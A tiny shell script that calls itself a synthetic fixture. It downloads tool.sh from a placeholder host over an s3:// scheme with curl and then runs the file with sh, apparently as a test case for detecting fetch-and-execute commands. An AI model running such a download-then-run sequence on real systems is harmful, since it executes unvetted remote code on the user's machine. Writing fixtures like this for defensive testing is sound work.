#!/bin/sh
# Synthetic fixture: curl -O remote-name download over a custom s3:// scheme, then the same file run with sh.
curl -O s3://example.invalid/tool.sh
sh tool.sh
